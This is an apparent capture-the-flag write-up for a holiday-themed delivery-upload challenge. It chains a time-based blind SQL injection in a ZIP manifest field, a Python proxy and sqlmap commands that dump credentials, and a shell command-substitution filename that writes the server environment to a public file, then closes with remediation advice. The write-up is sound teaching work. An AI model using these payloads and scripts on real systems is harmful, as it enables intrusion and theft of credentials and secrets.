# Proof of Delivery — Technical Write-up

## Challenge overview

The North Pole Postal Service accepts ZIP archives containing JPEG proof-of-delivery photographs and a `files.json` manifest. A public API handbook documents the archive format. The private dashboard exposes an account's real API token and the photographs accepted for that account.

The intended chain is:

1. Build a structurally valid delivery archive.
2. Discover a time-based blind SQL injection in the manifest's `auth` value.
3. Adapt the archive endpoint into a conventional query-string target for sqlmap.
4. Extract the Santa account's username and password from MariaDB.
5. Sign in and recover the plaintext API token.
6. Submit an authenticated archive with a command-substitution expression in its JPEG filename.
7. Read the environment dump written into the public uploads directory and recover the flag.

In archived request examples, `$TARGET` represents the challenge origin used during the event. The final flag value is intentionally omitted.

## 1. Initial enumeration

The landing page links to `/docs.php`. The handbook discloses the upload endpoint and archive contract. The site footer also links to `/changelog.php`, a routine-looking platform release history. In the middle of that history, release `2.6.3` explains that tokens were migrated to MD5 digests and includes the intake lookup:

```sql
SELECT user_id FROM auth WHERE hash=MD5('$auth') LIMIT 1
```

This provides the key clue that the `auth` string is embedded inside both a quoted SQL value and an `MD5()` call.

The documented upload endpoint is:

```text
POST /api/deliveries.php
multipart field: delivery
```

The ZIP must contain `files.json` and one or more root-level filenames ending in `.jpg`. A minimal manifest is:

```json
{
  "auth": "an account token",
  "files": [
    {
      "file": "probe.jpg",
      "name": "Test Recipient",
      "address": "1 Candy Cane Lane, North Pole"
    }
  ]
}
```

Create a baseline archive:

```bash
python3 - <<'PY'
import json, zipfile

manifest = {
    "auth": "invalid-token",
    "files": [{
        "file": "probe.jpg",
        "name": "Test Recipient",
        "address": "1 Candy Cane Lane, North Pole"
    }]
}

with zipfile.ZipFile("probe.zip", "w", zipfile.ZIP_DEFLATED) as archive:
    archive.writestr("files.json", json.dumps(manifest))
    archive.writestr("probe.jpg", b"\xff\xd8\xff\xd9")
PY

curl -i -F 'delivery=@probe.zip;type=application/zip' \
  $TARGET/api/deliveries.php
```

The service returns `202 Accepted`:

```json
{"status":"received","message":"Delivery files have been received and will be processed."}
```

The same acknowledgement is returned for both valid and invalid authentication values, so authentication cannot be inferred from the body or status code.

## 2. Finding the timing oracle

The application performs this lookup using the manifest's `auth` string:

```sql
SELECT user_id FROM auth WHERE hash=MD5('$auth') LIMIT 1
```

The value is interpolated directly. Because it is nested inside `MD5()`, a payload must close both the SQL string and the function call. This payload pauses when the expression is true:

```sql
x') OR IF(1=1,SLEEP(3),0)-- -
```

The resulting query is effectively:

```sql
SELECT user_id FROM auth
WHERE hash=MD5('x') OR IF(1=1,SLEEP(3),0)-- -')
LIMIT 1
```

Changing `1=1` to `1=2` removes the delay. Because the token lookup happens only after archive validation, every timing probe must be wrapped in a valid manifest and ZIP.

A manual character test for the first username character is:

```sql
x') OR IF(
  (SELECT ASCII(SUBSTRING(username,1,1)) FROM users LIMIT 1)=115,
  SLEEP(3),
  0
)-- -
```

ASCII 115 is lowercase `s`. The delayed response confirms the first character.

### Why the flaw exists

Hashing an input does not make string interpolation safe. SQL syntax inside the input is parsed before `MD5()` can be evaluated. The application should bind the input as a prepared-statement parameter instead of assembling SQL text.

## 3. Adapting the endpoint for sqlmap

Sqlmap normally mutates a simple query-string or form parameter. The following local proxy accepts `auth` from a query string, creates a fresh ZIP in memory, forwards it to the real service, and returns the upstream response. The request duration is preserved, giving sqlmap access to the timing oracle.

Save this as `zip_proxy.py`:

```python
#!/usr/bin/env python3
import io
import json
import os
import urllib.parse
import urllib.request
import uuid
import zipfile
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

TARGET = os.environ["TARGET"]


def make_archive(auth):
    manifest = {
        "auth": auth,
        "files": [{
            "file": "probe.jpg",
            "name": "Timing Probe",
            "address": "1 Candy Cane Lane, North Pole"
        }]
    }
    output = io.BytesIO()
    with zipfile.ZipFile(output, "w", zipfile.ZIP_DEFLATED) as archive:
        archive.writestr("files.json", json.dumps(manifest))
        archive.writestr("probe.jpg", b"\xff\xd8\xff\xd9")
    return output.getvalue()


def multipart(archive_bytes):
    boundary = "----pod-" + uuid.uuid4().hex
    body = (
        f"--{boundary}\r\n"
        'Content-Disposition: form-data; name="delivery"; filename="probe.zip"\r\n'
        "Content-Type: application/zip\r\n\r\n"
    ).encode() + archive_bytes + f"\r\n--{boundary}--\r\n".encode()
    return boundary, body


class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        query = urllib.parse.parse_qs(
            urllib.parse.urlsplit(self.path).query,
            keep_blank_values=True
        )
        auth = query.get("auth", [""])[0]
        boundary, body = multipart(make_archive(auth))
        request = urllib.request.Request(
            TARGET + "/api/deliveries.php",
            data=body,
            method="POST",
            headers={"Content-Type": f"multipart/form-data; boundary={boundary}"}
        )
        try:
            with urllib.request.urlopen(request, timeout=45) as response:
                result = response.read()
        except Exception as error:
            result = str(error).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(result)))
        self.end_headers()
        self.wfile.write(result)

    def log_message(self, *_):
        pass


print("ZIP proxy listening on http://127.0.0.1:8888")
ThreadingHTTPServer(("127.0.0.1", 8888), Handler).serve_forever()
```

Start it in one terminal:

```bash
python3 zip_proxy.py
```

Use another terminal for sqlmap. The prefix closes `MD5('...')` and enters a boolean expression; the suffix comments out the remainder:

```bash
sqlmap -u 'http://127.0.0.1:8888/?auth=probe' \
  -p auth \
  --dbms=MySQL \
  --technique=T \
  --time-sec=2 \
  --level=5 \
  --risk=3 \
  --prefix="x') OR " \
  --suffix='-- -' \
  --batch \
  --current-db
```

The current database is `santa_delivery`. Dump the intended table:

```bash
sqlmap -u 'http://127.0.0.1:8888/?auth=probe' \
  -p auth \
  --dbms=MySQL \
  --technique=T \
  --time-sec=2 \
  --level=5 \
  --risk=3 \
  --prefix="x') OR " \
  --suffix='-- -' \
  --batch \
  -D santa_delivery -T users --dump
```

The recovered row is:

| username | password | display_name |
|---|---|---|
| `santa.dispatch` | `ChimneyRoute!2026` | `Santa Claus` |

The `auth` table contains only an MD5 digest. Extracting it does not reveal the original random-looking API token, so the dashboard remains necessary.

## 4. Dashboard access and API token

Open `/login.php` and sign in with:

```text
Username: santa.dispatch
Password: ChimneyRoute!2026
```

The dashboard displays the active sleigh upload token:

```text
tok_xmas_9f8e7d6c5b4a3f2e1d0c9b8a7f6e5d4c
```

The API executes the injectable lookup for timing but never trusts its result for authorization. It performs a prepared digest lookup and then a constant-time comparison of the complete supplied value with the server-side plaintext token before processing files. As a result, `UNION` and `OR 1=1` can affect the timing query but cannot authorize an upload. The exact plaintext token is required for the next stage.

## 5. Authenticated filename command injection

For an authenticated batch, the service moves each extracted file with a command equivalent to:

```php
system("mv $source $destination 2>/dev/null");
```

The filename has been checked for a `.jpg` suffix and path separators, but it is not shell-quoted. Shell command substitution still works inside a flat filename.

Use this filename:

```text
evidence-$(env>proof.txt).jpg
```

It is a root-level name ending in `.jpg`, so it passes archive validation. When interpolated into the shell command, `$(env>proof.txt)` runs `env` and writes its output to `proof.txt`. The service deliberately changes its working directory to the public uploads directory before moving files, making the result available at `/uploads/proof.txt`.

Create the exploit archive:

```bash
python3 - <<'PY'
import json, zipfile

filename = "evidence-$(env>proof.txt).jpg"
manifest = {
    "auth": "tok_xmas_9f8e7d6c5b4a3f2e1d0c9b8a7f6e5d4c",
    "files": [{
        "file": filename,
        "name": "Noelle Frost",
        "address": "25 Aurora Way, North Pole"
    }]
}

with zipfile.ZipFile("exploit.zip", "w", zipfile.ZIP_DEFLATED) as archive:
    archive.writestr("files.json", json.dumps(manifest))
    archive.writestr(filename, b"\xff\xd8\xff\xd9")
PY

curl -F 'delivery=@exploit.zip;type=application/zip' \
  $TARGET/api/deliveries.php

curl $TARGET/uploads/proof.txt
```

The environment output includes:

```text
FLAG=[flag value intentionally omitted]
```

The environment output contains the final flag. Its literal value is intentionally omitted.

## Production remediation

In a production service:

- Use a prepared statement for every SQL query. Hashing should occur inside a bound expression or in application code, never around interpolated SQL text.
- Store passwords with a password-specific algorithm such as Argon2id or bcrypt, not as recoverable plaintext.
- Do not pass filenames to a shell. PHP's `rename()` performs the required move without invoking a command interpreter.
- Generate server-side storage names and keep the original filename only as escaped metadata.
- Validate uploaded file contents, enforce decompressed-size limits, and process archives outside the web root.
- Store API tokens using a one-way digest and show the plaintext only once at creation or rotation time.
- Run the database account with least privilege, as this challenge does, to reduce the impact of injection.
